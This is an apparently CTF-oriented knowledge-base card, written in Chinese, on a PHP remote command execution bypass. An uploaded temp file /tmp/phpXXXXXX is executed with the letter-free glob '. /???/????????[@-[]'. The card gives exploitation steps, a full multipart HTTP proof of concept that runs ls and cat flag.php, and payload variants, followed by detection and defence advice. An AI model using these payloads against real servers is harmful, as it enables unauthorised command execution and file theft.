---
id: web-php-rce-command-glob-tmp-upload-charclass-source
title: 无字母命令执行：用 glob 字符类 [@-[] 匹配 PHP 上传临时文件名并 source 执行
type: scenario
domain: web
path: web/php/rce
technique: php-command-glob-tmp-upload-charclass-source
aliases:
- . /???/????????[@-[]
- 临时文件命令执行
- /tmp/phpXXXXXX
- glob 字符类绕过字母过滤
- 上传临时文件 source
tags:
- php
- rce
- command-injection
- glob
- temp-file
- file-upload
- filter-bypass
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V841
  verified_at: '2026-11-16T03:17:53+08:00'
  notes: '已对照原文与图09-11核对：同一 multipart 请求上传 3.php 内容 #!/bin/sh+ls 并提交 c=.%20/???/????????[@-[]，响应回显 flag.php/index.php（图10），改为 cat flag.php 后读出 flag（图11），X-Powered-By PHP/7.3.11。核对时修正卡片过滤条件：原正则 /\;|[a-z]|`|\%|\x09|\x26|\>|\</i 并未禁数字（[a-z]/i 禁大小写字母），已把『数字』误述改为『字母（大小写）』并在触发条件注明数字未禁但不需要。dedup 对 web-php-rce-regex-whitelist-glob-tmp-upload-exec 为 likely_duplicate（同一临时文件 source 原语，但白名单 . /t*/* 与黑名单字符类 [@-[] 属不同绕过向量），保留为 related 变体。原文未标注版本，未设置 affected_versions。'
---

## 一句话结论

当 `system($c)` 的过滤禁止字母（`[a-z]/i` 同时匹配大小写）、分号与重定向符，但放行 `. / ? [ ] @ -` 等符号时，可在同一个 POST 请求里上传一个内容为 shell 命令的 PHP 临时文件（`/tmp/phpXXXXXX`），并提交 `c=. /???/????????[@-[]`：glob 用 `?` 匹配任意字符、用字符类 `[@-[]`（ASCII `@` 到 `[`，覆盖大写字母 A-Z）匹配随机文件名中的大写字母，路径被展开为上传临时文件后由 shell 内建 `.`（source）执行其中的命令。

## 原理

- **PHP 上传临时文件**：multipart 上传的文件在请求处理期间被保存为 `/tmp/phpXXXXXX`（前缀 `php` + 6 位随机大小写字母），默认在请求结束时删除；因此上传和命令执行必须在同一请求内完成，移动/保存是否成功不影响临时文件存在。
- **shell 的 source 内建**：`.`（等价 `source`）读取并执行指定文件中的 shell 命令；临时文件开头可写 `#!/bin/sh`，内容为 `ls`、`cat flag.php` 等。
- **glob 匹配**：shell 在解析阶段做路径名展开。`?` 匹配任意单个字符，`phpXXXXXX` 共 9 个字符，因此 `/???/????????[@-[]` 中 `/???` 匹配 `/tmp`，`????????` 匹配前 8 个字符，`[@-[]` 是方括号字符类，按 ASCII 范围表示 `@` 到 `[`，其中包含 `A-Z` 的大写字母，用来匹配临时文件名最后一位的随机大写字母。
- **为什么用字符类而不是字母**：过滤把字母（含大小写）全部拦掉，无法直接写 `[A-Z]`；而 `@`、`[`、`-` 这些符号未被过滤，用它们的字符区间等价表达大写字母集合。由于临时文件随机位含大小写，命中最后一位为大写的临时文件即可；若匹配到多个候选，shell 会依次 source，通常也能达到执行效果。
- **与白名单 glob 场景的区别**：这里过滤的是字母而非限制白名单；关键是在完全写不出字母的情况下，仍能用符号字符类表达「大写字母」，从而定位随机临时文件名。

## 触发条件

- 存在 `system($_GET['c'])` 等命令执行点，过滤禁止字母（大小写）、分号、反引号、`%`、`\t`、`&`、`>`、`<`（数字未被禁但本手法并不需要），但允许 `.`、`/`、`?`、`[`、`]`、`@`、`-`、空格（或其 URL 编码）。
- PHP 文件上传默认配置（上传临时目录存在，临时文件在请求结束前保留）。
- 攻击者能在同一请求中同时提交文件与命令参数（multipart 表单即可）。
- `sh` 支持 `.` source 与 glob 路径展开。

## 利用步骤

1. 构造 multipart 请求：文件字段（任意名，如 `file`）上传内容为 `#!/bin/sh` 换行 `ls` 的文件（扩展名任意，如 `3.php`）。
2. 同一请求的 `c` 参数提交 `. /???/????????[@-[]`（空格可用 `%20` 或 `+`）。
3. 服务器执行 `system` 时，PHP 上传的临时文件已存在，glob 展开为 `/tmp/phpXXXXXX`，`.` 执行其中 `ls`，页面回显当前目录（如 `flag.php index.php`）。
4. 修改上传文件内容为 `cat flag.php`，重复请求，回显 flag。
5. 若未命中，可尝试调整 `?` 数量、字符类范围（如 `[@-[]`）或上传多个文件增加匹配概率。

## PoC

```http
POST /?c=.%20/???/????????[@-[] HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="file"; filename="3.php"
Content-Type: application/octet-stream

#!/bin/sh
ls
------X
Content-Disposition: form-data; name="submit"

submit
------X--
```

回显目录后把文件内容改为 `cat flag.php` 再次提交即可读出 flag。原文在 PHP 7.3.11 靶场实测成功。

## 变体与关联

- 同类临时文件 source 但过滤条件不同（白名单只允许 `. / * t 空格`）的案例见 [[web-php-rce-regex-whitelist-glob-tmp-upload-exec]]，其 payload 为 `. /t*/*`；本卡的关键差异是字母全禁时用 `[@-[]` 字符类表达大写字母。
- 引号拼接/通配符读 flag 的等价改写见 [[web-php-rce-shell-exec-quote-concat-glob-flag]] 与 [[web-php-rce-command-name-blacklist-equivalent-rewrites]]。
- 若临时文件路径不在 `/tmp` 或文件名格式不同，可先用 `?`、`*` 枚举 `/???`、`/???/???` 等路径，再调整字符类范围。

## 检测与防御

- **上传处理**：上传后立即 `move_uploaded_file` 到非可执行目录并重命名；限制上传大小与类型；确保临时目录与 Web 目录分离。
- **命令执行**：禁止把用户输入拼进 `system`/`shell_exec` 等函数；使用参数化调用与白名单。
- **检测**：请求参数中出现 `. /`、`???/`、`[@-[]` 等 glob/source 特征，或同一请求同时含文件上传与命令参数时告警；监控 `/tmp/php*` 被 shell 读取/执行的行为。
